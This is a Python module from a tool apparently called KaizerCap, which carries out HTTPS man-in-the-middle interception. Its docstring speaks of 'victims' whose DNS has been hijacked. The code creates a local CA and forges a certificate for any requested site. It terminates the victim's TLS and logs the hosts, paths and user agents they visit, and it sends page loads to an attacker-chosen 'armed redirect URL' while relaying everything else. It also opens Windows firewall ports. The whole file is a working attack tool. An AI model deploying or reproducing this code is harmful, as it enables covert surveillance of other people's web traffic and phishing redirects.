"""HTTPS interception: local CA, TLS-terminating proxy, HTTP companion.

How a victim's HTTPS reaches us
-------------------------------
The DNS hijack answers every A query with our address (the redirect target is
exempted), so the browser opens TCP 443 to this machine. This module completes
the TLS handshake with a certificate signed by KaizerCap's local CA, reads the
decrypted request and either

* answers it with ``302 Found`` pointing at the armed redirect URL, or
* relays the connection to the real server (transparent pass-through), so
  pages keep working while their URLs and titles become visible.

The same listener pair handles cleartext HTTP on port 80, which matters as soon
as DNS points the victim at us: without it their HTTP would hit a closed port.

Caveats that are inherent to TLS, not to this implementation:

* the browser shows a certificate warning until ``kaizercap-ca.pem`` is
  installed as a trusted root on the device;
* HTTP/3 (QUIC) bypasses a TCP proxy. Victims' QUIC goes to our address with
  nothing listening on UDP 443, so the stack replies "port unreachable" and the
  browser falls back to TCP - which lands here;
* clients with a cached DNS entry, DoH or ECH never ask us and simply get
  forwarded, exactly as before.
"""

from __future__ import annotations

import html
import os
import re
import select
import socket
import ssl
import subprocess
import threading
import time
from datetime import datetime, timedelta, timezone
from typing import Any, Callable
from urllib.parse import urlsplit

from .. import util
from . import webview

try:  # pragma: no cover - exercised by the presence check on the target host
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import ExtendedKeyUsageOID, NameOID

    HAVE_CRYPTOGRAPHY = True
except Exception:  # pragma: no cover
    HAVE_CRYPTOGRAPHY = False

__all__ = ["CertAuthority", "TLSProxy", "HAVE_CRYPTOGRAPHY",
           "ensure_firewall_rule"]

MAX_CONNECTIONS = 96
HEAD_TIMEOUT = 15.0
IDLE_TIMEOUT = 30.0
RELAY_IDLE = 120.0
MAX_HEAD = 65536
_NAME_RE = re.compile(r"^[a-z0-9*._-]{1,253}$")
_NAV_DESTS = ("document", "iframe", "frame", "embed", "object")


def ensure_firewall_rule(ports: list[int], name: str = "KaizerCap MITM") -> tuple[bool, str]:
    """Best-effort Windows Firewall inbound allow rule for the MITM listeners.

    Only runs inside an elevated process; a non-admin or non-Windows host just
    reports why it was skipped. Failures never stop the proxy.
    """
    if not util.is_windows():
        return False, "not Windows"
    if not util.is_admin():
        return False, "not elevated"
    flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
    ports = [int(p) for p in ports if p]
    try:
        show = subprocess.run(
            ["netsh", "advfirewall", "firewall", "show", "rule", f"name={name}"],
            capture_output=True, text=True, timeout=10, creationflags=flags)
        if show.returncode == 0 and name in (show.stdout or ""):
            return True, "firewall rule present"
        # Replace any stale rule with the current ports.
        subprocess.run(
            ["netsh", "advfirewall", "firewall", "delete", "rule", f"name={name}"],
            capture_output=True, text=True, timeout=10, creationflags=flags)
        add = subprocess.run(
            ["netsh", "advfirewall", "firewall", "add", "rule", f"name={name}",
             "dir=in", "action=allow", "protocol=TCP",
             "localport=" + ",".join(str(p) for p in ports), "profile=any"],
            capture_output=True, text=True, timeout=10, creationflags=flags)
        if add.returncode == 0:
            return True, f"firewall rule added (TCP {','.join(str(p) for p in ports)})"
        detail = (add.stderr or add.stdout or "").strip().splitlines()
        return False, detail[-1] if detail else f"netsh exited {add.returncode}"
    except Exception as exc:
        return False, str(exc)


# --------------------------------------------------------------------------- #
# certificate authority
# --------------------------------------------------------------------------- #
class CertAuthority:
    """A local CA plus an on-disk cache of per-server-name leaf certificates."""

    def __init__(self, directory: str | None = None):
        base = directory or os.path.join(os.path.expanduser("~"), ".kaizercap", "ca")
        self.directory = base
        self.ca_cert_path = os.path.join(base, "kaizercap-ca.pem")
        self.ca_key_path = os.path.join(base, "kaizercap-ca.key")
        self._leaf_dir = os.path.join(base, "leaves")
        self._lock = threading.RLock()
        self._cert: Any = None
        self._key: Any = None
        self._cache: dict[str, tuple[str, str]] = {}

    # -- lifecycle -------------------------------------------------------- #
    @property
    def available(self) -> bool:
        return HAVE_CRYPTOGRAPHY

    def ensure(self) -> None:
        """Create the CA on first use and load it afterwards."""
        if not HAVE_CRYPTOGRAPHY:
            raise RuntimeError("the 'cryptography' package is not installed")
        with self._lock:
            if self._cert is not None and self._key is not None:
                return
            os.makedirs(self._leaf_dir, exist_ok=True)
            if os.path.exists(self.ca_cert_path) and os.path.exists(self.ca_key_path):
                with open(self.ca_cert_path, "rb") as fh:
                    self._cert = x509.load_pem_x509_certificate(fh.read())
                with open(self.ca_key_path, "rb") as fh:
                    self._key = serialization.load_pem_private_key(fh.read(), password=None)
                return
            self._generate()

    def _generate(self) -> None:
        key = ec.generate_private_key(ec.SECP256R1())
        now = datetime.now(timezone.utc)
        name = x509.Name([
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, "KaizerCap"),
            x509.NameAttribute(NameOID.COMMON_NAME, "KaizerCap Local CA"),
        ])
        cert = (
            x509.CertificateBuilder()
            .subject_name(name)
            .issuer_name(name)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - timedelta(days=1))
            .not_valid_after(now + timedelta(days=3650))
            .add_extension(x509.BasicConstraints(ca=True, path_length=0), critical=True)
            .add_extension(
                x509.KeyUsage(
                    digital_signature=True, content_commitment=False,
                    key_encipherment=False, data_encipherment=False,
                    key_agreement=False, key_cert_sign=True, crl_sign=True,
                    encipher_only=False, decipher_only=False,
                ),
                critical=True,
            )
            .add_extension(x509.SubjectKeyIdentifier.from_public_key(key.public_key()),
                           critical=False)
            .sign(key, hashes.SHA256())
        )
        os.makedirs(self.directory, exist_ok=True)
        with open(self.ca_cert_path, "wb") as fh:
            fh.write(cert.public_bytes(serialization.Encoding.PEM))
        with open(self.ca_key_path, "wb") as fh:
            fh.write(key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.PKCS8,
                encryption_algorithm=serialization.NoEncryption(),
            ))
        try:
            os.chmod(self.ca_key_path, 0o600)
        except Exception:
            pass
        # Leaves issued by a previous CA cannot chain to this one.
        for entry in os.listdir(self._leaf_dir):
            try:
                os.remove(os.path.join(self._leaf_dir, entry))
            except OSError:
                pass
        self._cert, self._key = cert, key

    # -- leaf issuance ----------------------------------------------------- #
    def leaf(self, server_name: str) -> tuple[str, str]:
        """Return ``(cert_path, key_path)`` for a server name, issuing on demand."""
        san = (server_name or "").strip().lower().rstrip(".")
        if not san or not _NAME_RE.match(san):
            raise ValueError(f"cannot issue a certificate for {server_name!r}")
        with self._lock:
            self.ensure()
            cached = self._cache.get(san)
            if cached and os.path.exists(cached[0]) and os.path.exists(cached[1]):
                return cached
            cert_path = os.path.join(self._leaf_dir, san + ".pem")
            key_path = os.path.join(self._leaf_dir, san + ".key")
            if os.path.exists(cert_path) and os.path.exists(key_path):
                self._cache[san] = (cert_path, key_path)
                return cert_path, key_path
            key = ec.generate_private_key(ec.SECP256R1())
            now = datetime.now(timezone.utc)
            cert = (
                x509.CertificateBuilder()
                .subject_name(x509.Name([
                    x509.NameAttribute(NameOID.ORGANIZATION_NAME, "KaizerCap"),
                    x509.NameAttribute(NameOID.COMMON_NAME, san[:64]),
                ]))
                .issuer_name(self._cert.subject)
                .public_key(key.public_key())
                .serial_number(x509.random_serial_number())
                .not_valid_before(now - timedelta(days=1))
                .not_valid_after(now + timedelta(days=90))
                .add_extension(x509.SubjectAlternativeName([x509.DNSName(san)]),
                               critical=False)
                .add_extension(x509.BasicConstraints(ca=False, path_length=None),
                               critical=True)
                .add_extension(
                    x509.ExtendedKeyUsage([ExtendedKeyUsageOID.SERVER_AUTH]),
                    critical=False,
                )
                .add_extension(
                    x509.AuthorityKeyIdentifier.from_issuer_public_key(
                        self._key.public_key()),
                    critical=False,
                )
                .add_extension(
                    x509.SubjectKeyIdentifier.from_public_key(key.public_key()),
                    critical=False,
                )
                .sign(self._key, hashes.SHA256())
            )
            with open(cert_path, "wb") as fh:
                fh.write(cert.public_bytes(serialization.Encoding.PEM))
            with open(key_path, "wb") as fh:
                fh.write(key.private_bytes(
                    encoding=serialization.Encoding.PEM,
                    format=serialization.PrivateFormat.PKCS8,
                    encryption_algorithm=serialization.NoEncryption(),
                ))
            self._cache[san] = (cert_path, key_path)
            return cert_path, key_path

    def ca_der(self) -> bytes:
        """The CA certificate as DER, handy for a 'install this' download."""
        self.ensure()
        return self._cert.public_bytes(serialization.Encoding.DER)


# --------------------------------------------------------------------------- #
# proxy
# --------------------------------------------------------------------------- #
class TLSProxy:
    """TLS-terminating redirector / pass-through for hijacked port 443 traffic."""

    def __init__(self, bus: Any = None, *, redirect_url: str = "",
                 our_ip: str = "", http_port: int = 80, https_port: int = 443,
                 cert_dir: str | None = None,
                 on_request: Callable[..., None] | None = None,
                 resolver: Callable[..., Any] | None = None,
                 upstream_port: int = 443,
                 connect_timeout: float = 8.0,
                 verify_upstream: bool = True):
        self.bus = bus
        self.redirect_url = (redirect_url or "").strip()
        self.our_ip = our_ip
        self.req_http_port = int(http_port)
        self.req_https_port = int(https_port)
        self.https_port = int(https_port)
        self.http_port = int(http_port)
        self.ca = CertAuthority(cert_dir)
        self.on_request = on_request
        self.resolver = resolver or socket.getaddrinfo
        self.upstream_port = int(upstream_port)
        self.connect_timeout = float(connect_timeout)
        self.verify_upstream = bool(verify_upstream)

        self._lock = threading.RLock()
        self._running = False
        self._stop = threading.Event()
        self._listeners: list[socket.socket] = []
        self._threads: list[threading.Thread] = []
        self._active: set[Any] = set()
        self._sem = threading.BoundedSemaphore(MAX_CONNECTIONS)
        self._tls = threading.local()
        self._base_ctx: ssl.SSLContext | None = None
        self._ctx_cache: dict[str, ssl.SSLContext] = {}
        self._client_ctx: ssl.SSLContext | None = None
        self._default_leaf: tuple[str, str] | None = None

        self.http_hits = 0
        self.https_hits = 0
        self.redirected = 0
        self.passed = 0
        self.observed = 0
        self.errors = 0
        self.last_error = ""
        self.last_host = ""
        self.last_client = ""
        self.started_at = 0.0
        self.firewall_note = ""

    # -- state ------------------------------------------------------------ #
    @property
    def running(self) -> bool:
        return self._running

    def describe(self) -> dict[str, Any]:
        return {
            "active": self._running,
            "running": self._running,
            "https_port": self.https_port if self._running else 0,
            "http_port": self.http_port if self._running else 0,
            "redirect_url": self.redirect_url,
            "hits": self.redirected,
            "tls_hits": self.https_hits,
            "http_hits": self.http_hits,
            "passed": self.passed,
            "observed": self.observed,
            "errors": self.errors,
            "last_error": self.last_error,
            "last_host": self.last_host,
            "last_client": self.last_client,
            "ca_cert": self.ca.ca_cert_path,
            "ca_available": HAVE_CRYPTOGRAPHY,
            "firewall": self.firewall_note,
            "uptime": (time.time() - self.started_at) if self._running else 0.0,
        }

    def set_redirect_url(self, url: str) -> tuple[bool, str]:
        url = (url or "").strip()
        if any(ch in url for ch in "\r\n"):
            return False, "that is not a valid URL"
        if url and not url.lower().startswith(("http://", "https://")):
            url = "http://" + url
        with self._lock:
            self.redirect_url = url
        return True, url or "redirect cleared"

    def ensure_ca(self) -> tuple[bool, str]:
        if not HAVE_CRYPTOGRAPHY:
            return False, "the 'cryptography' package is not installed"
        try:
            self.ca.ensure()
            return True, self.ca.ca_cert_path
        except Exception as exc:
            return False, str(exc)

    # -- lifecycle -------------------------------------------------------- #
    def start(self, https_port: int | None = None,
              http_port: int | None = None) -> tuple[bool, str]:
        with self._lock:
            if self._running:
                return True, f"HTTPS MITM already on :{self.https_port}"
            if not HAVE_CRYPTOGRAPHY:
                return False, ("HTTPS MITM needs the 'cryptography' package "
                               "(pip install cryptography)")
            if https_port is not None:
                self.req_https_port = int(https_port)
            if http_port is not None:
                self.req_http_port = int(http_port)
            try:
                self.ca.ensure()
                self._default_leaf = self.ca.leaf("kaizercap.local")
                self._base_ctx = None
                self._ctx_cache.clear()
            except Exception as exc:
                self.last_error = f"certificate authority: {exc}"
                return False, self.last_error

            errors: list[str] = []
            https_sock = self._bind(self.req_https_port, errors)
            if https_sock is None:
                msg = errors[-1] if errors else "cannot bind the HTTPS port"
                self.last_error = msg
                return False, msg
            http_sock = self._bind(self.req_http_port, errors)
            self.https_port = int(https_sock.getsockname()[1])
            self.http_port = int(http_sock.getsockname()[1]) if http_sock else 0
            self._listeners = [s for s in (https_sock, http_sock) if s]
            self._threads = []
            self._stop.clear()
            self._running = True
            self.started_at = time.time()
            pairs = [(https_sock, "tls-accept", self._handle_https)]
            if http_sock is not None:
                pairs.append((http_sock, "http-accept", self._handle_http))
            for sock, name, handler in pairs:
                thread = threading.Thread(target=self._accept_loop,
                                          args=(sock, handler), name=name,
                                          daemon=True)
                self._threads.append(thread)
                thread.start()

        if self.req_https_port in (80, 443) or self.req_http_port in (80, 443):
            # LAN clients must be able to open TCP 80/443 to this host.
            try:
                _fw_ok, self.firewall_note = ensure_firewall_rule(
                    [self.https_port, self.http_port])
            except Exception as exc:
                self.firewall_note = str(exc)
        msg = f"HTTPS MITM on :{self.https_port}"
        if http_sock is not None:
            msg += f" (http :{self.http_port})"
        else:
            msg += " (http port busy - plain HTTP still redirected in path)"
        if self.firewall_note and not any(
                k in self.firewall_note for k in ("added", "present")):
            msg += f" [{self.firewall_note}]"
        if self.bus:
            self.bus.log(msg + f"; CA {self.ca.ca_cert_path}", "warn")
        return True, msg

    def stop(self) -> None:
        with self._lock:
            was = self._running
            self._running = False
            self._stop.set()
            listeners, self._listeners = self._listeners, []
            threads, self._threads = self._threads, []
            active = list(self._active)
        for sock in listeners:
            try:
                sock.close()
            except OSError:
                pass
        for sock in active:
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                sock.close()
            except OSError:
                pass
        for thread in threads:
            if thread is not threading.current_thread():
                thread.join(timeout=1.5)
        if was and self.bus:
            self.bus.log("HTTPS MITM stopped", "info")

    def _bind(self, port: int, errors: list[str]) -> socket.socket | None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(("0.0.0.0", int(port)))
            sock.listen(128)
            sock.settimeout(0.5)
            return sock
        except OSError as exc:
            errors.append(f"port {port}: {exc.strerror or exc}")
            try:
                sock.close()
            except OSError:
                pass
            return None

    # -- accept / serve --------------------------------------------------- #
    def _accept_loop(self, sock: socket.socket, handler: Callable[..., None]) -> None:
        while not self._stop.is_set():
            try:
                conn, addr = sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            if not self._sem.acquire(blocking=False):
                try:
                    conn.close()
                except OSError:
                    pass
                continue
            thread = threading.Thread(target=self._serve, args=(handler, conn, addr),
                                      daemon=True)
            try:
                thread.start()
            except Exception:
                self._sem.release()
                try:
                    conn.close()
                except OSError:
                    pass

    def _serve(self, handler: Callable[..., None], conn: socket.socket,
               addr: Any) -> None:
        try:
            conn.settimeout(IDLE_TIMEOUT)
            handler(conn, addr)
        except Exception as exc:
            self.errors += 1
            self.last_error = str(exc)
        finally:
            try:
                conn.close()
            except OSError:
                pass
            self._sem.release()

    # -- TLS contexts ----------------------------------------------------- #
    def _base_context(self) -> ssl.SSLContext:
        with self._lock:
            if self._base_ctx is None:
                cert, key = self._default_leaf or self.ca.leaf("kaizercap.local")
                ctx = self._server_context(cert, key)
                ctx.sni_callback = self._on_sni
                self._base_ctx = ctx
            return self._base_ctx

    @staticmethod
    def _server_context(cert_path: str, key_path: str) -> ssl.SSLContext:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.load_cert_chain(cert_path, key_path)
        try:
            # Force HTTP/1.1: an h2 stream would have to be parsed to redirect.
            ctx.set_alpn_protocols(["http/1.1"])
        except Exception:
            pass
        return ctx

    def _context_for(self, name: str) -> ssl.SSLContext:
        with self._lock:
            ctx = self._ctx_cache.get(name)
            if ctx is not None:
                return ctx
            cert, key = self.ca.leaf(name)
            ctx = self._server_context(cert, key)
            self._ctx_cache[name] = ctx
            return ctx

    def _on_sni(self, sslobj: Any, server_name: str | None, _ctx: Any) -> None:
        if not server_name:
            return
        self._tls.sni = server_name
        try:
            sslobj.context = self._context_for(server_name)
        except Exception as exc:
            self.errors += 1
            self.last_error = f"certificate for {server_name}: {exc}"

    # -- handlers --------------------------------------------------------- #
    def _is_redirect_target(self, host: str) -> bool:
        """True when ``host`` is the redirect destination itself.

        DNS already exempts it, but a victim with a cached spoofed answer can
        still land here; redirecting it to itself would be an endless loop, so
        such requests are always passed through to the real server.
        """
        if not self.redirect_url:
            return False
        try:
            target = (urlsplit(self.redirect_url).hostname or "").lower().rstrip(".")
        except Exception:
            return False
        name = (host or "").lower().rstrip(".")
        return bool(target and name and name == target)

    def _handle_https(self, conn: socket.socket, addr: Any) -> None:
        self.https_hits += 1
        client = str(addr[0]) if addr else ""
        self._tls.sni = ""
        try:
            tls = self._base_context().wrap_socket(conn, server_side=True)
        except (ssl.SSLError, OSError) as exc:
            self.errors += 1
            self.last_error = f"tls handshake: {exc}"
            return
        sni = getattr(self._tls, "sni", "") or ""
        with self._lock:
            self._active.add(tls)
        try:
            head = self._read_head(tls)
            info = self._parse_head(head)
            if info:
                method, path, headers = info
            else:
                method, path, headers = "", "/", {}
            host = (headers.get("host") or sni or "").split(":")[0].strip().lower()
            self.last_client = client
            self.last_host = host or sni
            self.observed += 1
            self._notify(client, self.last_host, path, method,
                         headers.get("user-agent", ""), sni, "HTTPS")
            url = self.redirect_url
            if (url and info and not self._is_redirect_target(host)
                    and self._should_redirect(path, headers)):
                self._send_redirect(tls, url)
                self.redirected += 1
                return
            name = host or sni
            if not name:
                self._send_simple(tls, 400)
                return
            self._passthrough(tls, name, head, upstream_port=self.upstream_port,
                              tls_out=True)
        finally:
            with self._lock:
                self._active.discard(tls)
            try:
                tls.close()
            except OSError:
                pass

    def _handle_http(self, conn: socket.socket, addr: Any) -> None:
        self.http_hits += 1
        client = str(addr[0]) if addr else ""
        with self._lock:
            self._active.add(conn)
        try:
            head = self._read_head(conn)
            info = self._parse_head(head)
            if not info:
                return
            method, path, headers = info
            host = (headers.get("host") or "").split(":")[0].strip().lower()
            self.last_client = client
            self.last_host = host
            self.observed += 1
            self._notify(client, host, path, method,
                         headers.get("user-agent", ""), "", "HTTP")
            url = self.redirect_url
            if (url and not self._is_redirect_target(host)
                    and self._should_redirect(path, headers)):
                self._send_redirect(conn, url)
                self.redirected += 1
                return
            if not host:
                self._send_simple(conn, 400)
                return
            self._passthrough(conn, host, head, upstream_port=80, tls_out=False)
        finally:
            with self._lock:
                self._active.discard(conn)

    def _notify(self, client: str, host: str, path: str, method: str,
                user_agent: str, sni: str, proto: str) -> None:
        if not self.on_request:
            return
        try:
            self.on_request(client=client, host=host, path=path, method=method,
                            user_agent=user_agent, sni=sni, proto=proto)
        except Exception:
            pass

    # -- HTTP helpers ----------------------------------------------------- #
    @staticmethod
    def _read_head(sock: Any) -> bytes:
        data = b""
        deadline = time.time() + HEAD_TIMEOUT
        while b"\r\n\r\n" not in data and len(data) < MAX_HEAD:
            if time.time() > deadline:
                break
            try:
                chunk = sock.recv(16384)
            except (socket.timeout, TimeoutError, ssl.SSLError, OSError):
                break
            if not chunk:
                break
            data += chunk
        return data

    @staticmethod
    def _parse_head(data: bytes) -> tuple[str, str, dict[str, str]] | None:
        if not data:
            return None
        idx = data.find(b"\r\n\r\n")
        raw = data[:idx] if idx >= 0 else data[:8192]
        text = raw.decode("latin-1", "replace")
        lines = text.split("\r\n")
        if not lines:
            return None
        parts = lines[0].split(" ")
        if len(parts) < 2:
            return None
        method, target = parts[0].upper(), parts[1]
        headers: dict[str, str] = {}
        for line in lines[1:]:
            if not line:
                break
            if ":" in line:
                key, _, value = line.partition(":")
                headers[key.strip().lower()] = value.strip()
        path = target
        if target.startswith(("http://", "https://")):
            try:
                split = urlsplit(target)
                path = split.path + (("?" + split.query) if split.query else "")
                if split.netloc and not headers.get("host"):
                    headers["host"] = split.netloc
            except Exception:
                path = "/"
        return method, (path or "/"), headers

    @staticmethod
    def _should_redirect(path: str, headers: dict[str, str]) -> bool:
        """Only page loads are redirected, so the target page's assets load."""
        dest = (headers.get("sec-fetch-dest") or "").lower()
        if dest:
            return dest in _NAV_DESTS
        accept = (headers.get("accept") or "").lower()
        if "text/html" in accept or "application/xhtml" in accept:
            return True
        if headers.get("x-requested-with"):
            return False
        return not webview._is_static(path)

    @staticmethod
    def _send_redirect(sock: Any, url: str) -> None:
        safe = html.escape(url, quote=True)
        body = (
            "<!doctype html><html><head><meta charset='utf-8'>"
            "<title>Redirecting</title></head><body style='font:16px system-ui;"
            "background:#0f1115;color:#d7dde5;padding:48px'>"
            f"<p>Redirecting to <a style='color:#4ea1ff' href=\"{safe}\">{safe}</a></p>"
            "</body></html>"
        ).encode("utf-8")
        head = (
            "HTTP/1.1 302 Found\r\n"
            f"Location: {url}\r\n"
            "Content-Type: text/html; charset=utf-8\r\n"
            f"Content-Length: {len(body)}\r\n"
            "Cache-Control: no-store, no-cache, must-revalidate\r\n"
            "Pragma: no-cache\r\n"
            "Connection: close\r\n\r\n"
        ).encode("latin-1", "replace")
        try:
            sock.sendall(head + body)
        except (ssl.SSLError, OSError):
            pass

    @staticmethod
    def _send_simple(sock: Any, code: int) -> None:
        reason = {204: "No Content", 400: "Bad Request", 502: "Bad Gateway"}.get(code, "Error")
        try:
            sock.sendall(f"HTTP/1.1 {code} {reason}\r\nConnection: close\r\n\r\n".encode())
        except (ssl.SSLError, OSError):
            pass

    # -- pass-through ----------------------------------------------------- #
    def _client_context(self) -> ssl.SSLContext:
        with self._lock:
            if self._client_ctx is None:
                if self.verify_upstream:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = True
                    ctx.verify_mode = ssl.CERT_REQUIRED
                else:
                    # Test / lab upstreams with self-signed certificates.
                    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                try:
                    ctx.set_alpn_protocols(["http/1.1"])
                except Exception:
                    pass
                self._client_ctx = ctx
            return self._client_ctx

    def _upstream(self, name: str, port: int) -> socket.socket:
        try:
            infos = self.resolver(name, port, 0, socket.SOCK_STREAM)
        except TypeError:
            infos = self.resolver(name, port, type=socket.SOCK_STREAM)
        last: Exception | None = None
        for family, stype, proto, _canon, sockaddr in infos or []:
            sock = None
            try:
                sock = socket.socket(family, stype, proto)
                sock.settimeout(self.connect_timeout)
                sock.connect(sockaddr)
                return sock
            except OSError as exc:
                last = exc
                if sock is not None:
                    try:
                        sock.close()
                    except OSError:
                        pass
        raise OSError(f"cannot reach {name}:{port} ({last or 'no address'})")

    def _passthrough(self, client: Any, name: str, first: bytes, *,
                     upstream_port: int, tls_out: bool) -> None:
        try:
            up = self._upstream(name, upstream_port)
        except OSError as exc:
            self.errors += 1
            self.last_error = str(exc)
            self._send_simple(client, 502)
            return
        try:
            if tls_out:
                up = self._client_context().wrap_socket(up, server_hostname=name)
            if first:
                up.sendall(first)
            self._relay(client, up)
            self.passed += 1
        except (ssl.SSLError, OSError) as exc:
            self.errors += 1
            self.last_error = f"pass-through {name}: {exc}"
        finally:
            try:
                up.close()
            except OSError:
                pass

    def _relay(self, a: Any, b: Any) -> None:
        socks = [a, b]
        deadline = time.time() + RELAY_IDLE
        while not self._stop.is_set():
            try:
                readable, _, _ = select.select(socks, [], [], 1.0)
            except (OSError, ValueError):
                return
            if not readable:
                if time.time() > deadline:
                    return
                continue
            deadline = time.time() + RELAY_IDLE
            for sock in readable:
                try:
                    data = sock.recv(65536)
                except (ssl.SSLWantReadError, socket.timeout, TimeoutError):
                    continue
                except (ssl.SSLError, OSError):
                    return
                if not data:
                    return
                other = b if sock is a else a
                try:
                    other.sendall(data)
                except (ssl.SSLError, OSError):
                    return
